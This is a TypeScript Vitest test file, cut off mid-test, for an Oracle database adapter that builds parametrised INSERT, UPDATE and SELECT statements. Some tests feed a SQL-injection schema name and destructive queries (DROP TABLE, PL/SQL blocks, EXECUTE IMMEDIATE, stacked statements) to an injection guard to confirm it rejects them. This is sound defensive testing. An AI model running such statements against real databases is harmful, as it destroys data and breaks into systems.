// ═══════════════════════════════════════════════════════════════════
// lib/handshake/adapters/oracle.test.ts — Fase 18.2
// ═══════════════════════════════════════════════════════════════════

import { beforeEach, describe, expect, it, vi } from 'vitest';

// Mock del schema service antes del import del adapter — tests aislados.
vi.mock('@/lib/services/oracle/schema', async () => {
  const actual = await vi.importActual<
    typeof import('@/lib/services/oracle/schema')
  >('@/lib/services/oracle/schema');
  return {
    ...actual,
    getTableSchema: vi.fn(),
  };
});

import {
  decodeCursor,
  encodeCursor,
  oracleHandshakeAdapter,
  oracleIdentityKindFor,
} from './oracle';
import {
  SchemaDiscoveryError,
  UnknownNativeTypeError,
  UnsafeSerializationError,
  UnsupportedOperationError,
  type ActionProfile,
  type AssembleRequestInput,
  type ResolvedIdentity,
} from './types';
import type { ServiceCredentials } from '@/lib/services/credentials';
import {
  getTableSchema,
  type OracleTableSchema,
} from '@/lib/services/oracle/schema';

const mockGetTableSchema = getTableSchema as ReturnType<typeof vi.fn>;

const FAKE_CREDS: ServiceCredentials = {
  host: 'oracle.example.com',
  serviceName: 'orclpdb',
  user: 'app',
  password: 'secret',
};

// ────────────────────────────────────────────────────────────────────
// Fixtures
// ────────────────────────────────────────────────────────────────────

function makeEmployeesTableSchema(): OracleTableSchema {
  return {
    schema: 'HR',
    table: { name: 'EMPLOYEES', schema: 'HR', tableType: 'TABLE', estimatedRows: 500 },
    columns: [
      { name: 'ID', ordinalPosition: 1, dataType: 'number',
        nativeType: 'oracle:number', rawDataType: 'NUMBER', nullable: false,
        numericPrecision: 10, numericScale: 0,
        isIdentity: true, isPrimaryKey: true },
      { name: 'EMAIL', ordinalPosition: 2, dataType: 'varchar2',
        nativeType: 'oracle:varchar2', rawDataType: 'VARCHAR2', nullable: false,
        characterMaxLength: 255,
        isIdentity: false, isPrimaryKey: false },
      { name: 'STATUS', ordinalPosition: 3, dataType: 'varchar2',
        nativeType: 'oracle:varchar2', rawDataType: 'VARCHAR2', nullable: false,
        characterMaxLength: 20,
        isIdentity: false, isPrimaryKey: false },
      { name: 'CREATED_AT', ordinalPosition: 4, dataType: 'timestamp',
        nativeType: 'oracle:timestamp', rawDataType: 'TIMESTAMP(6)', nullable: false,
        isIdentity: false, isPrimaryKey: false },
    ],
    primaryKey: ['ID'],
    identityColumn: 'ID',
  };
}

const SNAPSHOT_TABLE: any = {
  resource: 'table',
  schema: 'HR',
  table: { name: 'EMPLOYEES', schema: 'HR', tableType: 'TABLE', estimatedRows: 500 },
  columns: [
    { name: 'ID', ordinalPosition: 1, dataType: 'number', nativeType: 'oracle:number',
      rawDataType: 'NUMBER', nullable: false,
      numericPrecision: 10, numericScale: 0,
      isIdentity: true, isPrimaryKey: true },
    { name: 'EMAIL', ordinalPosition: 2, dataType: 'varchar2', nativeType: 'oracle:varchar2',
      rawDataType: 'VARCHAR2', nullable: false,
      characterMaxLength: 255, isIdentity: false, isPrimaryKey: false },
    { name: 'STATUS', ordinalPosition: 3, dataType: 'varchar2', nativeType: 'oracle:varchar2',
      rawDataType: 'VARCHAR2', nullable: false,
      characterMaxLength: 20, isIdentity: false, isPrimaryKey: false },
    { name: 'CREATED_AT', ordinalPosition: 4, dataType: 'timestamp', nativeType: 'oracle:timestamp',
      rawDataType: 'TIMESTAMP(6)', nullable: false,
      isIdentity: false, isPrimaryKey: false },
  ],
  primaryKey: ['ID'],
  identityColumn: 'ID',
};

const SNAPSHOT_QUERY: any = {
  resource: 'query',
  schema: 'HR',
};

beforeEach(() => {
  mockGetTableSchema.mockReset();
});

// ════════════════════════════════════════════════════════════════════
// adapter metadata
// ════════════════════════════════════════════════════════════════════

describe('oracleHandshakeAdapter — metadata', () => {
  it('service key is "oracle"', () => {
    expect(oracleHandshakeAdapter.service).toBe('oracle');
  });

  it('displayName is "Oracle"', () => {
    expect(oracleHandshakeAdapter.displayName).toBe('Oracle');
  });
});

// ════════════════════════════════════════════════════════════════════
// actionProfile — 4 mappable ops
// ════════════════════════════════════════════════════════════════════

describe('actionProfile — 4 mappable ops', () => {
  it.each([
    ['table', 'insert',  'reciprocal', 'externalId', false, true,  true,  false],
    ['table', 'update',  'outbound',   'externalId', true,  true,  false, false],
    ['table', 'select',  'inbound',    'insertOnly', false, false, true,  true ],
    ['query', 'execute', 'inbound',    'insertOnly', false, true,  true,  true ],
  ] as const)('%s:%s → contract=%s, identityKind=%s', (
    resource, operation, contract, identityKind,
    needsIdentity, hasOutbound, hasInbound, batchInbound,
  ) => {
    const p = oracleHandshakeAdapter.actionProfile(resource, operation);
    expect(p.service).toBe('oracle');
    expect(p.contract).toBe(contract);
    expect(p.identityKind).toBe(identityKind);
    expect(p.needsIdentity).toBe(needsIdentity);
    expect(p.hasOutbound).toBe(hasOutbound);
    expect(p.hasInbound).toBe(hasInbound);
    expect(p.batchInbound).toBe(batchInbound);
  });

  it('throws UnsupportedOperationError for unknown op', () => {
    expect(() => oracleHandshakeAdapter.actionProfile('table', 'merge'))
      .toThrow(UnsupportedOperationError);
    expect(() => oracleHandshakeAdapter.actionProfile('table', 'delete'))
      .toThrow(UnsupportedOperationError);
    expect(() => oracleHandshakeAdapter.actionProfile('table', 'upsert'))
      .toThrow(UnsupportedOperationError);
    expect(() => oracleHandshakeAdapter.actionProfile('procedure', 'call'))
      .toThrow(UnsupportedOperationError);
  });

  it('throws UnsupportedOperationError for unknown resource', () => {
    expect(() => oracleHandshakeAdapter.actionProfile('package', 'execute'))
      .toThrow(UnsupportedOperationError);
  });

  it('helper oracleIdentityKindFor matches profile', () => {
    expect(oracleIdentityKindFor('table', 'insert')).toBe('externalId');
    expect(oracleIdentityKindFor('table', 'select')).toBe('insertOnly');
    expect(oracleIdentityKindFor('query', 'execute')).toBe('insertOnly');
  });
});

// ════════════════════════════════════════════════════════════════════
// Native types catalog (35 = 6 system + 29 data)
// ════════════════════════════════════════════════════════════════════

describe('nativeTypes catalog', () => {
  it('exposes 6 system + 29 data = 35 types', () => {
    const types = oracleHandshakeAdapter.nativeTypes();
    expect(types).toHaveLength(35);
    const system = types.filter((t) => t.systemField);
    const data   = types.filter((t) => !t.systemField);
    expect(system).toHaveLength(6);
    expect(data).toHaveLength(29);
  });

  it('returns deep clones (mutation-safe)', () => {
    const a = oracleHandshakeAdapter.nativeTypes();
    a[0]!.canonical = 'Boolean';
    const b = oracleHandshakeAdapter.nativeTypes();
    expect(b[0]!.canonical).not.toBe('Boolean');
  });

  it('all data types have canonical mapping (no null)', () => {
    const data = oracleHandshakeAdapter.nativeTypes().filter((t) => !t.systemField);
    for (const t of data) {
      expect(t.canonical).not.toBeNull();
    }
  });

  it('rowid/urowid/bfile are read-only (writable=false)', () => {
    const types = oracleHandshakeAdapter.nativeTypes();
    const ro = types.filter((t) => !t.writable);
    const roKeys = ro.map((t) => t.nativeType).sort();
    expect(roKeys).toEqual(['oracle:bfile', 'oracle:rowid', 'oracle:urowid']);
  });
});

describe('nativeTypeToCanonical / canonicalToNativeType / isWritable', () => {
  it.each([
    ['oracle:number',                   'Decimal'],
    ['oracle:integer',                  'Long'],
    ['oracle:float',                    'Float'],
    ['oracle:binary_float',             'Float'],
    ['oracle:binary_double',            'Double'],
    ['oracle:char',                     'String'],
    ['oracle:varchar2',                 'String'],
    ['oracle:nchar',                    'String'],
    ['oracle:nvarchar2',                'String'],
    ['oracle:long',                     'Text'],
    ['oracle:clob',                     'Text'],
    ['oracle:nclob',                    'Text'],
    ['oracle:blob',                     'Binary'],
    ['oracle:bfile',                    'Binary'],
    ['oracle:raw',                      'Binary'],
    ['oracle:long_raw',                 'Binary'],
    ['oracle:date',                     'Timestamp'],
    ['oracle:timestamp',                'Timestamp'],
    ['oracle:timestamp_with_tz',        'Timestamp'],
    ['oracle:timestamp_with_local_tz',  'Timestamp'],
    ['oracle:interval_year_to_month',   'String'],
    ['oracle:interval_day_to_second',   'String'],
    ['oracle:rowid',                    'String'],
    ['oracle:urowid',                   'String'],
    ['oracle:xmltype',                  'Text'],
    ['oracle:json',                     'Object'],
    ['oracle:boolean',                  'Boolean'],
    ['oracle:vector',                   'Vector'],
    ['oracle:sdo_geometry',             'Geometry'],
  ] as const)('%s → %s', (nativeType, expected) => {
    expect(oracleHandshakeAdapter.nativeTypeToCanonical(nativeType)).toBe(expected);
  });

  it('unknown native → null', () => {
    expect(oracleHandshakeAdapter.nativeTypeToCanonical('oracle:unknown')).toBeNull();
  });

  it.each([
    ['String',    'oracle:varchar2'],
    ['Text',      'oracle:clob'],
    ['Boolean',   'oracle:boolean'],
    ['Integer',   'oracle:integer'],
    ['Long',      'oracle:integer'],
    ['Decimal',   'oracle:number'],
    ['Float',     'oracle:binary_float'],
    ['Double',    'oracle:binary_double'],
    ['Date',      'oracle:date'],
    ['Timestamp', 'oracle:timestamp'],
    ['Time',      'oracle:timestamp'],
    ['Object',    'oracle:json'],
    ['Array',     'oracle:json'],
    ['Enum',      'oracle:varchar2'],
    ['Binary',    'oracle:raw'],
    ['Vector',    'oracle:vector'],
    ['Geometry',  'oracle:sdo_geometry'],
    ['UUID',      'oracle:varchar2'],
    ['Email',     'oracle:varchar2'],
    ['URL',       'oracle:varchar2'],
    ['Phone',     'oracle:varchar2'],
  ] as const)('canonical %s → %s', (canonical, expected) => {
    expect(oracleHandshakeAdapter.canonicalToNativeType(canonical)).toBe(expected);
  });

  it.each([
    'GeoPoint', 'Geohash', 'Attachment', 'Media', 'TimeSeries',
  ] as const)('canonical %s → null (no Oracle equivalent)', (canonical) => {
    expect(oracleHandshakeAdapter.canonicalToNativeType(canonical)).toBeNull();
  });

  it('isWritable: known true, unknown false', () => {
    expect(oracleHandshakeAdapter.isWritable('oracle:varchar2')).toBe(true);
    expect(oracleHandshakeAdapter.isWritable('oracle:bfile')).toBe(false);
    expect(oracleHandshakeAdapter.isWritable('oracle:rowid')).toBe(false);
    expect(oracleHandshakeAdapter.isWritable('oracle:nope')).toBeFalsy();
  });
});

// ════════════════════════════════════════════════════════════════════
// discoverSchema — resource=table happy path
// ════════════════════════════════════════════════════════════════════

describe('discoverSchema — resource=table', () => {
  it('calls getTableSchema and produces serviceData with descriptors', async () => {
    mockGetTableSchema.mockResolvedValueOnce(makeEmployeesTableSchema());

    const snap = await oracleHandshakeAdapter.discoverSchema(FAKE_CREDS, {
      resource: 'table',
      schema:   'HR',
      table:    'EMPLOYEES',
    });

    expect(snap.service).toBe('oracle');
    expect(snap.version).toBe('oracle19c+');
    const data = snap.serviceData;
    expect(data.resource).toBe('table');
    expect(data.schema).toBe('HR');
    expect(data.table?.name).toBe('EMPLOYEES');
    expect(data.table?.tableType).toBe('TABLE');
    expect(data.table?.estimatedRows).toBe(500);
    expect(data.columns).toHaveLength(4);
    expect(data.primaryKey).toEqual(['ID']);
    expect(data.identityColumn).toBe('ID');

    // IDENTITY + rawDataType propagated
    expect(data.columns![0]!.isIdentity).toBe(true);
    expect(data.columns![0]!.rawDataType).toBe('NUMBER');
    expect(data.columns![3]!.rawDataType).toBe('TIMESTAMP(6)');
  });

  it('omits identityColumn when no IDENTITY column', async () => {
    mockGetTableSchema.mockResolvedValueOnce({
      ...makeEmployeesTableSchema(),
      identityColumn: undefined,
    } as any);

    const snap = await oracleHandshakeAdapter.discoverSchema(FAKE_CREDS, {
      resource: 'table', schema: 'HR', table: 'EMPLOYEES',
    });
    expect(snap.serviceData.identityColumn).toBeUndefined();
  });

  it('throws SchemaDiscoveryError when getTableSchema fails', async () => {
    mockGetTableSchema.mockRejectedValueOnce(new Error('Table not found'));

    await expect(
      oracleHandshakeAdapter.discoverSchema(FAKE_CREDS, {
        resource: 'table', schema: 'HR', table: 'GHOST',
      }),
    ).rejects.toThrow(SchemaDiscoveryError);
  });

  it('preserves underlying error in cause chain', async () => {
    const inner = new Error('ORA-01017: invalid username/password');
    mockGetTableSchema.mockRejectedValueOnce(inner);

    try {
      await oracleHandshakeAdapter.discoverSchema(FAKE_CREDS, {
        resource: 'table', schema: 'HR', table: 'EMPLOYEES',
      });
    } catch (e) {
      expect(e).toBeInstanceOf(SchemaDiscoveryError);
      expect((e as SchemaDiscoveryError).cause).toBe(inner);
    }
  });

  it('throws when missing table for resource=table', async () => {
    await expect(
      oracleHandshakeAdapter.discoverSchema(FAKE_CREDS, {
        resource: 'table', schema: 'HR',
      } as any),
    ).rejects.toThrow(/missing table/);
  });
});

describe('discoverSchema — resource=query', () => {
  it('does not call getTableSchema and stores schema only (uppercased)', async () => {
    const snap = await oracleHandshakeAdapter.discoverSchema(FAKE_CREDS, {
      resource: 'query', schema: 'hr',
    });

    expect(mockGetTableSchema).not.toHaveBeenCalled();
    expect(snap.serviceData.resource).toBe('query');
    expect(snap.serviceData.schema).toBe('HR');     // uppercased per Oracle convention
    expect(snap.serviceData.table).toBeUndefined();
    expect(snap.serviceData.columns).toBeUndefined();
  });
});

describe('discoverSchema — error handling', () => {
  it('throws when missing resource', async () => {
    await expect(
      oracleHandshakeAdapter.discoverSchema(FAKE_CREDS, { schema: 'HR' } as any),
    ).rejects.toThrow(/missing resource/);
  });

  it('throws when missing schema', async () => {
    await expect(
      oracleHandshakeAdapter.discoverSchema(FAKE_CREDS, { resource: 'table' } as any),
    ).rejects.toThrow(/missing schema/);
  });

  it('rejects malicious schema name (injection guard)', async () => {
    await expect(
      oracleHandshakeAdapter.discoverSchema(FAKE_CREDS, {
        resource: 'query',
        schema:   "schema'; DROP TABLE x; --",
      }),
    ).rejects.toThrow(/invalid schema name/);
  });

  it('throws on unsupported resource', async () => {
    await expect(
      oracleHandshakeAdapter.discoverSchema(FAKE_CREDS, {
        resource: 'package',
        schema:   'HR',
      }),
    ).rejects.toThrow(/unsupported resource/);
  });
});

// ════════════════════════════════════════════════════════════════════
// assembleRequest — table:insert
// ════════════════════════════════════════════════════════════════════

function buildInput(
  partial: Partial<AssembleRequestInput> & { profile: ActionProfile },
): AssembleRequestInput {
  return {
    serviceSchemaSnapshot: SNAPSHOT_TABLE,
    resolvedOutbound:      {},
    identity:              { kind: 'none' } as ResolvedIdentity,
    ...partial,
  };
}

describe('assembleRequest — table:insert', () => {
  const profile = oracleHandshakeAdapter.actionProfile('table', 'insert');

  it('builds parametrized INSERT with named binds + RETURNING clause', () => {
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      resolvedOutbound: { EMAIL: 'alice@x.com', STATUS: 'active' },
    }));

    expect(out.useExactFieldNames).toBe(true);
    expect(out.schema).toBe('HR');
    expect(out.table).toBe('EMPLOYEES');
    expect(out.identityColumn).toBe('ID');
    expect(out.returningColumn).toBe('ID');
    expect(out.primaryKey).toBe('ID');

    expect(out.sql).toBe(
      'INSERT INTO "HR"."EMPLOYEES" ("EMAIL", "STATUS") VALUES (:p0, :p1) ' +
      'RETURNING "ID" INTO :__externalId__',
    );
    expect(out.parameters).toEqual({ p0: 'alice@x.com', p1: 'active' });
  });

  it('excludes IDENTITY column even when user binds it (driver auto-populates)', () => {
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      resolvedOutbound: { ID: 999, EMAIL: 'a@b.com' },  // user tries to bind ID
    }));

    expect(out.parameters).toEqual({ p0: 'a@b.com' });
    expect(out.sql).not.toContain('"ID"  ');
    expect(out.sql).toBe(
      'INSERT INTO "HR"."EMPLOYEES" ("EMAIL") VALUES (:p0) ' +
      'RETURNING "ID" INTO :__externalId__',
    );
  });

  it('uses single-PK as RETURNING fallback when no IDENTITY (legacy 11g)', () => {
    const snap = {
      ...SNAPSHOT_TABLE,
      identityColumn: undefined,
      primaryKey:     ['SKU'],
      columns: [{
        name: 'SKU', ordinalPosition: 1, dataType: 'varchar2', nativeType: 'oracle:varchar2',
        rawDataType: 'VARCHAR2', nullable: false,
        characterMaxLength: 50,
        isIdentity: false, isPrimaryKey: true,
      }, {
        name: 'TITLE', ordinalPosition: 2, dataType: 'varchar2', nativeType: 'oracle:varchar2',
        rawDataType: 'VARCHAR2', nullable: false,
        characterMaxLength: 255,
        isIdentity: false, isPrimaryKey: false,
      }],
    };
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      serviceSchemaSnapshot: snap,
      resolvedOutbound: { SKU: 'ABC-123', TITLE: 'Widget' },
    }));

    expect(out.identityColumn).toBeUndefined();
    expect(out.returningColumn).toBe('SKU');
    expect(out.primaryKey).toBe('SKU');
    expect(out.sql).toContain('RETURNING "SKU" INTO :__externalId__');
    expect(out.parameters).toEqual({ p0: 'ABC-123', p1: 'Widget' });
  });

  it('omits RETURNING when no IDENTITY and no single-PK', () => {
    const snap = {
      ...SNAPSHOT_TABLE,
      identityColumn: undefined,
      primaryKey:     [],
      columns: [{
        name: 'NAME', ordinalPosition: 1, dataType: 'varchar2', nativeType: 'oracle:varchar2',
        rawDataType: 'VARCHAR2', nullable: false,
        characterMaxLength: 100,
        isIdentity: false, isPrimaryKey: false,
      }],
    };
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      serviceSchemaSnapshot: snap,
      resolvedOutbound: { NAME: 'Foo' },
    }));

    expect(out.returningColumn).toBeUndefined();
    expect(out.sql).not.toContain('RETURNING');
    expect(out.sql).toBe('INSERT INTO "HR"."EMPLOYEES" ("NAME") VALUES (:p0)');
  });

  it('omits RETURNING for composite PK (no clear identity target)', () => {
    const snap = {
      ...SNAPSHOT_TABLE,
      identityColumn: undefined,
      primaryKey:     ['ORDER_ID', 'LINE_NO'],
      columns: [
        { name: 'ORDER_ID', ordinalPosition: 1, dataType: 'number',
          nativeType: 'oracle:number', rawDataType: 'NUMBER', nullable: false,
          isIdentity: false, isPrimaryKey: true },
        { name: 'LINE_NO', ordinalPosition: 2, dataType: 'number',
          nativeType: 'oracle:number', rawDataType: 'NUMBER', nullable: false,
          isIdentity: false, isPrimaryKey: true },
        { name: 'QTY', ordinalPosition: 3, dataType: 'number',
          nativeType: 'oracle:number', rawDataType: 'NUMBER', nullable: false,
          isIdentity: false, isPrimaryKey: false },
      ],
    };
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      serviceSchemaSnapshot: snap,
      resolvedOutbound: { ORDER_ID: 1, LINE_NO: 1, QTY: 5 },
    }));

    expect(out.returningColumn).toBeUndefined();
    expect(out.sql).not.toContain('RETURNING');
  });

  it('filters body to columns in snapshot (drift safety)', () => {
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      resolvedOutbound: { EMAIL: 'a@b.com', GHOST_COL: 'should-drop', STATUS: 'active' },
    }));

    expect(out.parameters).toEqual({ p0: 'a@b.com', p1: 'active' });
    expect(out.sql).toContain('("EMAIL", "STATUS")');
    expect(out.sql).not.toContain('GHOST_COL');
  });

  it('strips system fields from body', () => {
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      resolvedOutbound: { EMAIL: 'X', schema: 'override', table: 'override' },
    }));

    expect(out.schema).toBe('HR');
    expect(out.table).toBe('EMPLOYEES');
    expect(out.parameters).toEqual({ p0: 'X' });
  });

  it('escapes column names with double-quotes correctly', () => {
    const snap = {
      ...SNAPSHOT_TABLE,
      identityColumn: undefined,
      primaryKey: [],
      columns: [{
        name: 'weird"name', ordinalPosition: 1, dataType: 'varchar2',
        nativeType: 'oracle:varchar2', rawDataType: 'VARCHAR2', nullable: false,
        characterMaxLength: 50, isIdentity: false, isPrimaryKey: false,
      }],
    };
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      serviceSchemaSnapshot: snap,
      resolvedOutbound: { 'weird"name': 'X' },
    }));

    expect(out.sql).toContain('"weird""name"');  // doubled quote escape
  });

  it('throws when no valid column bindings', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        resolvedOutbound: { GHOST_A: 1, GHOST_B: 2 },
      })),
    ).toThrow(/no valid column bindings/);
  });

  it('throws when snapshot missing table', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        serviceSchemaSnapshot: { resource: 'table', schema: 'HR' },
      })),
    ).toThrow(/missing table/);
  });

  it('rejects unknown nativeType binding', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        resolvedOutbound: { EMAIL: 'X' },
        outboundBindings: [
          { serviceField: 'EMAIL', serviceNativeType: 'oracle:imaginary', required: false },
        ],
      })),
    ).toThrow(UnknownNativeTypeError);
  });

  it('rejects object value for text-class native', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        resolvedOutbound: { EMAIL: { foo: 'bar' } },
        outboundBindings: [
          { serviceField: 'EMAIL', serviceNativeType: 'oracle:varchar2', required: false },
        ],
      })),
    ).toThrow(UnsafeSerializationError);
  });

  it('rejects array value for clob (text-class)', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        resolvedOutbound: { STATUS: [1, 2, 3] },
        outboundBindings: [
          { serviceField: 'STATUS', serviceNativeType: 'oracle:clob', required: false },
        ],
      })),
    ).toThrow(UnsafeSerializationError);
  });

  it('allows object value for json (non-text)', () => {
    const snap = {
      ...SNAPSHOT_TABLE,
      identityColumn: undefined,
      primaryKey: [],
      columns: [{
        name: 'PAYLOAD', ordinalPosition: 1, dataType: 'json',
        nativeType: 'oracle:json', rawDataType: 'JSON', nullable: true,
        isIdentity: false, isPrimaryKey: false,
      }],
    };
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      serviceSchemaSnapshot: snap,
      resolvedOutbound: { PAYLOAD: { foo: 'bar' } },
      outboundBindings: [
        { serviceField: 'PAYLOAD', serviceNativeType: 'oracle:json', required: false },
      ],
    }));
    expect(out.parameters).toEqual({ p0: { foo: 'bar' } });
  });
});

// ════════════════════════════════════════════════════════════════════
// assembleRequest — table:update
// ════════════════════════════════════════════════════════════════════

describe('assembleRequest — table:update', () => {
  const profile = oracleHandshakeAdapter.actionProfile('table', 'update');

  it('builds parametrized UPDATE SET ... WHERE pk = :pk with named binds', () => {
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      identity: { kind: 'externalId', value: '42', serviceField: 'ID' },
      resolvedOutbound: { EMAIL: 'new@x.com', STATUS: 'closed' },
    }));

    expect(out.useExactFieldNames).toBe(true);
    expect(out.primaryKey).toBe('ID');
    expect(out.sql).toBe(
      'UPDATE "HR"."EMPLOYEES" SET "EMAIL" = :s0, "STATUS" = :s1 WHERE "ID" = :pk',
    );
    expect(out.parameters).toEqual({ s0: 'new@x.com', s1: 'closed', pk: '42' });
  });

  it('coerces numeric pk identity', () => {
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      identity: { kind: 'externalId', value: 42, serviceField: 'ID' },
      resolvedOutbound: { EMAIL: 'X' },
    }));
    expect((out.parameters as Record<string, unknown>).pk).toBe(42);
  });

  it('excludes PK column from SET clause', () => {
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      identity: { kind: 'externalId', value: '1', serviceField: 'ID' },
      resolvedOutbound: { ID: 'should-be-ignored', EMAIL: 'X' },
    }));
    expect(out.sql).toContain('SET "EMAIL" = :s0');
    expect(out.sql).not.toContain('SET "ID"');
    expect(out.parameters).toEqual({ s0: 'X', pk: '1' });
  });

  it('throws when identity is not externalId', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        identity: { kind: 'insertOnly' },
        resolvedOutbound: { EMAIL: 'X' },
      })),
    ).toThrow(/requires externalId identity/);
  });

  it('throws when identity.value is empty', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        identity: { kind: 'externalId', value: '', serviceField: 'ID' },
        resolvedOutbound: { EMAIL: 'X' },
      })),
    ).toThrow(/identity.value is empty/);
  });

  it('throws when no SET column bindings', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        identity: { kind: 'externalId', value: '1', serviceField: 'ID' },
        resolvedOutbound: {},
      })),
    ).toThrow(/no valid SET column bindings/);
  });

  it('throws when snapshot has no PK', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        serviceSchemaSnapshot: { ...SNAPSHOT_TABLE, primaryKey: [] },
        identity: { kind: 'externalId', value: '1', serviceField: 'ID' },
        resolvedOutbound: { EMAIL: 'X' },
      })),
    ).toThrow(/no primary key/);
  });

  it('throws when composite PK (Fase 18 limitation)', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        serviceSchemaSnapshot: { ...SNAPSHOT_TABLE, primaryKey: ['ORDER_ID', 'LINE_NO'] },
        identity: { kind: 'externalId', value: '1', serviceField: 'ORDER_ID' },
        resolvedOutbound: { EMAIL: 'X' },
      })),
    ).toThrow(/composite primary key/);
  });
});

// ════════════════════════════════════════════════════════════════════
// assembleRequest — table:select
// ════════════════════════════════════════════════════════════════════

describe('assembleRequest — table:select', () => {
  const profile = oracleHandshakeAdapter.actionProfile('table', 'select');

  it('builds SELECT * with OFFSET..FETCH FIRST default offset=0, limit=100', () => {
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({ profile }));

    expect(out.useExactFieldNames).toBe(true);
    expect(out.sql).toBe(
      'SELECT * FROM "HR"."EMPLOYEES" OFFSET :off ROWS FETCH FIRST :lim ROWS ONLY',
    );
    expect(out.parameters).toEqual({ off: 0, lim: 100 });
    expect(out.limit).toBe(100);
    expect(out.offset).toBe(0);
    expect(out.singlePage).toBe(true);
  });

  it('respects user-provided limit', () => {
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      resolvedOutbound: { limit: 500 },
    }));
    expect(out.limit).toBe(500);
    expect(out.parameters).toEqual({ off: 0, lim: 500 });
  });

  it('decodes cursor and applies offset', () => {
    const cursor = encodeCursor({ k: 'offset', v: 200 });
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      continuationToken: cursor,
    }));
    expect(out.offset).toBe(200);
    expect(out.parameters).toEqual({ off: 200, lim: 100 });
  });

  it('ignores invalid cursor (offset stays 0)', () => {
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      continuationToken: 'not-json',
    }));
    expect(out.offset).toBe(0);
  });

  it('ignores cross-service cursor (s != oracle)', () => {
    const mssqlCursor = JSON.stringify({ k: 'offset', v: 100, s: 'mssql' });
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      continuationToken: mssqlCursor,
    }));
    expect(out.offset).toBe(0);
  });
});

// ════════════════════════════════════════════════════════════════════
// assembleRequest — query:execute
// ════════════════════════════════════════════════════════════════════

describe('assembleRequest — query:execute', () => {
  const profile = oracleHandshakeAdapter.actionProfile('query', 'execute');

  it('builds parametrized query with named binds (p0..pN) from outbound bindings', () => {
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      serviceSchemaSnapshot: SNAPSHOT_QUERY,
      resolvedOutbound: {
        query: 'SELECT * FROM HR.EMPLOYEES WHERE ACTIVE = :p0 AND CREATED_AT > :p1',
        active: true,
        since:  '2026-01-01',
      },
      outboundBindings: [
        { serviceField: 'query',  serviceNativeType: 'oracle:query',     required: true },
        { serviceField: 'active', serviceNativeType: 'oracle:boolean',   required: true },
        { serviceField: 'since',  serviceNativeType: 'oracle:timestamp', required: true },
      ],
    }));

    expect(out.useExactFieldNames).toBe(true);
    expect(out.singlePage).toBe(true);
    expect(out.sql).toBe('SELECT * FROM HR.EMPLOYEES WHERE ACTIVE = :p0 AND CREATED_AT > :p1');
    expect(out.parameters).toEqual({ p0: true, p1: '2026-01-01' });
  });

  it('falls back to insertion order when outboundBindings absent', () => {
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      serviceSchemaSnapshot: SNAPSHOT_QUERY,
      resolvedOutbound: {
        query: 'SELECT 1 FROM DUAL WHERE A = :p0 AND B = :p1',
        a: 'first',
        b: 'second',
      },
    }));
    expect(out.parameters).toEqual({ p0: 'first', p1: 'second' });
  });

  it('runs SQL injection guard — rejects DROP', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        serviceSchemaSnapshot: SNAPSHOT_QUERY,
        resolvedOutbound: { query: 'DROP TABLE HR.EMPLOYEES' },
      })),
    ).toThrow(/blocked .+ keyword/);
  });

  it('runs guard — rejects BEGIN/END PL/SQL block (Oracle-specific)', () => {
    // Query without mid-`;` to bypass statement separator check first
    // and exercise the BEGIN keyword pattern explicitly.
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        serviceSchemaSnapshot: SNAPSHOT_QUERY,
        resolvedOutbound: { query: 'BEGIN NULL END' },
      })),
    ).toThrow(/BEGIN/);
  });

  it('runs guard — rejects DECLARE PL/SQL block', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        serviceSchemaSnapshot: SNAPSHOT_QUERY,
        resolvedOutbound: { query: 'DECLARE x NUMBER BEGIN END' },
      })),
    ).toThrow(/DECLARE|BEGIN/);
  });

  it('runs guard — rejects mid-query `;` separator', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        serviceSchemaSnapshot: SNAPSHOT_QUERY,
        resolvedOutbound: { query: 'SELECT 1 FROM DUAL; SELECT 2 FROM DUAL' },
      })),
    ).toThrow(/separator/);
  });

  it('runs guard — rejects EXECUTE IMMEDIATE', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        serviceSchemaSnapshot: SNAPSHOT_QUERY,
        resolvedOutbound: { query: "EXECUTE IMMEDIATE 'SELECT 1 FROM DUAL'" },
      })),
    ).toThrow(/EXECUTE IMMEDIATE/);
  });

  it('runs guard — rejects DBMS_SCHEDULER package call', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
